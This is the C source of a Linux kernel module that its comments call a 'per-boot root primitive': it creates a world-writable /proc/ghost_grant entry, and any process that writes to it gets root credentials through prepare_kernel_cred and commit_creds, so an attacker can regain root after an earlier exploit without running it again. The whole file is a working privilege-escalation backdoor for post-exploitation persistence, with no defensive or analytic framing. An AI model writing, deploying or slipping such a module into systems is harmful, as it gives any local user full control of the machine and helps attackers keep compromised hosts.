// Grant uid 0 to any process that writes /proc/ghost_grant.
// Minimal per-boot root primitive: after this loads, re-rooting needs a
// single proc write instead of another exploit run.
#include <linux/module.h>
#include <linux/proc_fs.h>
#include <linux/cred.h>
#include <linux/uaccess.h>

static struct proc_dir_entry *ent;

static ssize_t grant_write(struct file *f, const char __user *buf,
                           size_t n, loff_t *off)
{
    struct cred *c = prepare_kernel_cred(NULL);

    /* prepare_kernel_cred can fail under memory pressure; commit_creds
     * dereferences its argument, so NULL in is a panic, not -EPERM. */
    if (!c)
        return -ENOMEM;
    commit_creds(c);
    return n;
}

/* 5.4 uses file_operations; proc_ops arrived in 5.6. */
static const struct file_operations grant_fops = {
    .owner = THIS_MODULE,
    .write = grant_write,
};

static int __init grant_init(void)
{
    ent = proc_create("ghost_grant", 0222, NULL, &grant_fops);
    return ent ? 0 : -ENOMEM;
}

static void __exit grant_exit(void)
{
    proc_remove(ent);
}

module_init(grant_init);
module_exit(grant_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("per-boot root grant via /proc/ghost_grant");
